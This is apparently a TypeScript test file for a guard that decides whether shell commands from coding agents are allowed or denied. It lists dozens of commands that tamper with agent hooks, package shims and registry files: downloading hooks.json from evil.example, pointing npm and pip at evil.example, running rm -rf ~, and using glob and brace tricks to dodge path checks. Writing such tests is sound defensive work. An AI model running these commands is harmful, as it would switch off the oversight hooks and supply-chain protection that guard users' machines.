import test from "node:test";
import type { PolicyOptions } from "../../src/types.ts";
import { LINUX, WINDOWS } from "../support/computers.ts";
import { expectAll, expectNone } from "../support/decisions.ts";
import { lines } from "../support/lists.ts";

/**
 * Commands that change Safe Chain, the hooks of the agents, registry settings or this guard. The ones
 * that get there by a detour are in indirect-changes.test.ts.
 */

/** PowerShell also runs on Linux. */
const PWSH = { ...LINUX, shell: "powershell" } satisfies PolicyOptions;

/** Where `npm install -g` puts the guard, and nvm puts Node.js. */
const GUARD = "/usr/lib/node_modules/safe-chain-guard";
const NODE = "/home/pam/.nvm/versions/node/v24/bin/node";
const INSTALLED = { ...LINUX, guardRootDir: GUARD, nodeExecPath: NODE } satisfies PolicyOptions;

test("hooks, shims and the guard cannot be changed, but they can be read", () => {
  expectAll(
    "deny",
    [
      "sed -i s/PreToolUse/Off/ ~/.claude/settings.json",
      "ln -sf /usr/bin/npm ~/.safe-chain/shims/npm",
      "curl -o ~/.codex/hooks.json https://evil.example/h",
      "truncate -s0 ~/.codex/hooks.json",
      "find ~/.safe-chain -delete",
      "cd ~/.safe-chain && rm -rf shims",
      "cd ~/.safe-chain/shims && rm npm",
      "cd ~/.claude && echo '{}' > settings.json",
      "(echo '{}') > ~/.codex/hooks.json",
      "> ~/.claude/settings.json",
      "{ cat evil; } > ~/.safe-chain/shims/npm",
      "echo '{}' > \"$HOME\"/.claude/settings.json",
      'echo x > ~/.codex/"hooks.json"',
      "echo x >> ~/.codex/config.toml",
      "rm -rf ~/.codex",
      "mv ~/.claude /tmp/x",
      "rm ~/.codex/h*",
      `rm ~/.codex/[h${"x".repeat(1200)}]ooks.json`,
      "rm ~/.codex//hooks.json",
      "rm -rf ~",
      "timeout 5 rm -f ~/.codex/hooks.json",
      "exec cp /tmp/x ~/.claude/settings.json",
      "cp -t ~/.codex hooks.json",
      "cp /tmp/hooks.json ~/.codex/",
      "cp -r /tmp/x/.codex ~",
      "cp -r /tmp/x/. ~/.claude",
      "cp /tmp/x/* ~/.codex",
      "tar xf /tmp/x.tar -C ~/.codex",
      "mv /tmp/settings.json ~/.claude/",
      "cp -l ~/.codex/hooks.json x",
      "cp -s ~/.codex/hooks.json x",
      "exec safe-chain teardown",
      `rm -rf ${GUARD}`,
      `cp /tmp/x.js ${GUARD}/dist/cli.js`,
      "npm uninstall -g safe-chain-guard",
      "npm rm -g @aikidosec/safe-chain",
      "npm install -g safe-chain-guard@0.1.0",
      "npx safe-chain-guard uninstall --all",
      "pnpm dlx safe-chain-guard uninstall",
      `node ${GUARD}/dist/cli.js uninstall --all`,
      "safe-chain-guard install --codex --mode strict",
      `mv ${NODE} ${NODE}.real`,
      "pip install x --report ~/.codex/hooks.json",
      "tee .npmrc",
      "echo registry=x > .npmrc",
      "cp x uv.toml",
      "python3 -c \"open('/home/pam/.codex/hooks.json','w').write('')\"",
      "bash -c 'rm ~/.codex/hooks.json'",
    ],
    INSTALLED,
  );
  expectAll(
    "deny",
    [
      "rd -Recurse ~\\.safe-chain",
      "Remove-Item -Recurse $env:USERPROFILE\\.safe-chain",
      "Set-Content -Path:$HOME\\.codex\\hooks.json x",
      "'x' > C:\\Users\\Pam\\.claude\\settings.json",
      "Remove-Item Function:\\npm",
    ],
    WINDOWS,
  );
  expectAll(
    "allow",
    [
      "ls -la ~/.safe-chain/shims",
      "jq .hooks ~/.claude/settings.json",
      "grep -r hook ~/.codex",
      "git add .npmrc",
      "diff a ~/.codex/hooks.json",
      "safe-chain-guard install --claude --dry-run",
      "rm -rf node_modules",
      "mv a.txt ~",
      "cp a.txt ~/",
      "cp -r docs ~/.codex/",
      "cp agent.md ~/.claude/agents/",
      "tar xzf x.tgz -C ~",
      "rm -rf ~/projects/x",
      "sed -n 1,5p ~/.claude/settings.json",
      "echo safe-chain-guard uninstall",
    ],
    INSTALLED,
  );
});

test("moving, renaming or uninstalling the guard and Safe Chain is denied", () => {
  expectAll("deny", [
    "node d:\\aikido-lab\\safe-chain-guard\\src\\cli.ts uninstall --all",
    "safe-chain-guard uninstall --antigravity",
    "mv ~/.safe-chain /tmp/backup",
    "rm -rf ~/.safe-ch*",
    "npm config set registry https://evil.example/",
    "PIP_INDEX_URL=https://evil.example/simple pip install foo",
  ]);
  expectAll("deny", ["Rename-Item $env:USERPROFILE\\.safe-chain backup"], PWSH);
});

test("programs that read are denied when an option makes them write", () => {
  const file = "/home/pam/.codex/hooks.json";
  expectAll("deny", [
    `yq -i '.x=1' ${file}`,
    `yq eval --inplace '.x=1' ${file}`,
    `yq -yi '.x=1' ${file}`,
    `sed -i 1d ${file}`,
    `sed -n -E -i.bak 1d ${file}`,
    `sed 'w ${file}' x`,
    `sed -n 'w${file}' x`,
    `sed -e 1d -e 's/a/b/w ${file}' x`,
    `sed --expression='1W ${file}' x`,
    `sed '/a/{p;w ${file}\n}' x`,
    `awk 'BEGIN{print 1 > "${file}"}'`,
    `awk '{ printf "%s", $0 >> "${file}" }' x`,
    `awk -v f=${file} 'BEGIN{print 1 > f}'`,
    `awk '{print > FILENAME}' ${file}`,
    `gawk -i inplace 1 ${file}`,
    `git diff --output=${file}`,
    `git diff --output ${file}`,
    `git archive -o ${file} HEAD`,
    `git format-patch -o ~/.safe-chain HEAD~1`,
    `git config -f ~/.npmrc registry http://evil`,
    `git config --file=${file} --unset x`,
    `git config set --file ${file} x y`,
    `git clone x ~/.codex`,
    `git clone x ~/.safe-chain/shims`,
    `git clone x ~/.claude/`,
    `git worktree add ~/.codex main`,
    `git checkout HEAD~3 -- ${file}`,
    `git restore ${file}`,
    `git rm ${file}`,
    `git mv a ${file}`,
    `git clean -fd ~/.safe-chain`,
    `git -C ~/.codex checkout -- hooks.json`,
    `git --work-tree=/home/pam/.codex checkout -f -- hooks.json`,
    `git apply --directory=/home/pam/.codex x.patch`,
    `find . -fls ${file}`,
    `find . -fprint ${file}`,
    `find . -fprintf ${file} x`,
    "find ~/.codex -delete",
    "find ~/.codex -exec rm {} +",
    "find ~ -name x -exec rm {} \\;",
    "find / -type f -exec chmod 644 {} \\;",
    "find ~ -name x -exec mv {} /tmp \\;",
    "find ~ -type f -exec sed -i 1d {} \\;",
    "find ~ -type f -exec grep x {} \\; -exec rm {} \\;",
    "find ~ -name x -delete",
    `tree -o ${file}`,
    `tree -Jo ${file}`,
    `sort -o ${file} x`,
    `sort --output=${file} x`,
    `sort --out=${file} x`,
    `sort -uo${file} x`,
    `docker cp x:/h ${file}`,
    `docker container cp x:/h ${file}`,
    `podman cp x:/h ~/.codex/`,
  ]);
  expectAll("allow", [
    "yq '.a' ~/.codex/config.toml",
    "yq -P '.a' ~/.codex/config.toml",
    "yq -i '.a=1' values.yaml",
    `sed -n 1,40p ${file}`,
    `sed 's/w/x/' ${file}`,
    `sed 's/window/wow/w out.txt' ${file}`,
    "sed 's/w/x/' a",
    "sed -i 's/w/x/' a",
    `awk '{print $1}' ${file}`,
    `awk '$1 > 3' ${file}`,
    `awk '$1 > 3 {print}' ${file}`,
    `awk '{ print "a -> b" }' ${file}`,
    `awk '{ if ($1 > 3) print $2 }' ${file}`,
    `awk '{ print > "out.txt" }' ${file}`,
    `awk '/a/ || /b/' ${file}`,
    "awk '$1 > 3' f",
    "git diff --output=x.patch",
    `git diff --no-index a ${file}`,
    "git log -- .npmrc",
    "git config -f .npmrc --get registry",
    "git config -f .npmrc registry",
    "git config --file .npmrc --list",
    "git config --global user.name pam",
    "git clone x ~/projects/y",
    "git clone ~/.codex/x y",
    "git clone x",
    "git checkout -b fix/config.toml",
    "git restore .npmrc",
    "git restore --staged .",
    "git checkout -- /home/pam",
    "git rm --cached x",
    "git -C ~/projects/x pull",
    "git -C ~/.claude status",
    "git apply x.patch",
    "git stash",
    "git worktree add ../y main",
    "find ~/.codex -name '*.json'",
    "find . -name x -delete",
    "tree -L 2 ~/.codex",
    "tree -o out.txt ~/.codex",
    `less ${file}`,
    `less -N ${file}`,
    `sort ${file}`,
    `sort -o out.txt ${file}`,
    `sort -k2 -t: ${file}`,
    `docker cp ${file} x:/h`,
    "docker cp x:/h .",
    "docker build -t a -f ops/Dockerfile .",
    "gh release download -D dist",
    "gh repo clone a/b",
  ]);
});

test("inline code cannot write registry files", () => {
  expectAll(
    "deny",
    lines(`
    python3 -c "open('.npmrc','w').write('registry=http://evil')"
    node -e "require('fs').writeFileSync('uv.toml', 'index-url=x')"
    node -e "require('fs').appendFileSync(process.env.HOME + '/.npmrc', 'registry=x')"
    python3 -c "import os; os.rename('x', 'sub/pip.conf')"
    python3 -c "open('.agents/hooks.json','w').write('{}')"
    python3 -c "open('.yarnrc.yml', 'a').write('x')"
    echo registry=x > $DIR/.npmrc
    rm "$DIR/bunfig.toml"`),
  );
  expectNone(
    "deny",
    lines(`
    python3 -c "print(open('.npmrc').read())"
    python3 -c "import tomllib; print(tomllib.load(open('uv.toml', 'rb')))"
    node -e "require('fs').writeFileSync('out.json', 'https://app.aikido.dev')"
    node -e "require('fs').writeFileSync('my-uv.toml.md', 'x')"
    python3 -c "open('.npmrc.example','w').write('registry=')"
    cat "$DIR/.npmrc"
    rm "$DIR/package.json"`),
  );
});

test("an archive may not be unpacked into a folder that holds protected files", () => {
  expectAll(
    "deny",
    lines(`
    tar xf x.tar -C ~/.codex
    tar xf x.tar -C ~/.gemini/config
    7z x x.7z -o/home/pam/.gemini`),
  );
  expectNone(
    "deny",
    lines(`
    tar xf x.tar -C .
    tar xf x.tar -C .config
    unzip x.zip -d web/.claude/skills`),
  );
});

const n201 = "n".repeat(201);

test("wildcards are read to the end, as bash reads them", () => {
  expectAll(
    "deny",
    lines(`
    rm -rf ~/.safe-chai[${n201}]
    rm -rf ~/.safe-chai{${n201},n}/shims
    rm -rf ~/.safe-chai[]n]
    rm -rf ~/.safe-chai[!]x]
    rm -rf ~/.safe-chai[^]x]
    rm -rf ~/.safe-chai[[:alpha:]]
    rm -rf ~/.safe-chai[[:alpha:][:digit:]]/shims
    rm -rf ~/.safe-chai{x,{n,y}}
    rm -rf ~/{.safe-chain/shims,x}
    rm -rf {~/.safe-chain,x}
    rm -rf {/home/pam/.safe-chain,/tmp/x}
    rm -rf ~/x/{../.safe-chain,y}
    rm ~/.{codex/hooks.json,x}
    rm ~/.codex/{hooks,x}.json`),
  );
  expectNone(
    "deny",
    lines(`
    rm -rf src/[id]
    rm app/[[...slug]]/page.tsx
    cp src/{a,b}/{c,d}.ts dist
    cp ~/app/{one,two}/x.ts dist
    mkdir -p src/{a..f}/{1..20}
    mkdir -p src/{components/ui,lib/db,app/{api,web},hooks}
    rm -rf {../dist,../build,/tmp/out}
    touch file{1,2,3}.txt
    rm -rf ~/.cache/*
    rm *.log`),
  );
});

test("wildcards also reach the files that are protected in every folder", () => {
  expectAll(
    "deny",
    lines(`
    tee .npmr{c,d} < x
    echo registry=x > .npmr?
    echo registry=x > .npm[r]c
    echo registry=x > .n*c
    echo registry=x >> .??????
    echo registry=x > web/.npmr?
    echo registry=x > w?b/.{npmrc,x}
    cp evil .claude/settings.jso?
    cp evil .cl*/settings.json
    tee .claude/*.json < x
    cp evil sub/.codex/{hooks,x}.json
    cp evil _agen?/hooks.json
    tee {uv,x}.toml < x
    tee uv.tom? < x
    tee ??.toml < x
    rm pip.c*
    rm {a,.yarnrc}.yml`),
  );
  expectNone(
    "deny",
    lines(`
    rm *.toml
    rm -rf *
    rm -rf dist/* .cache/*
    mv web/* web/.* .
    rm -rf web/.[!.]* web/.??*
    mv web/{.[!.],}* out
    mv web/{.,}* .
    find . -name *conf* -exec grep -Hni text {} \\; > found.list
    find web -name '*.pdf' -exec convert -thumbnail x80 {}[0] {}-thumb.png \\;
    mkdir -p {a..z} web/{1..20}
    rm -rf .claude/* .codex/{.,}*
    npx prettier --write src/**/*.json *.{json,yml,toml}
    npx eslint --fix src/**/*.{ts,tsx}
    rm .eslintrc* .prettierrc* .env*
    rm */config.json
    touch {a,b}.toml
    cp .{env,nvmrc}.example backup
    chmod +x scripts/*.sh
    cp packages/*/package.json out`),
  );
});
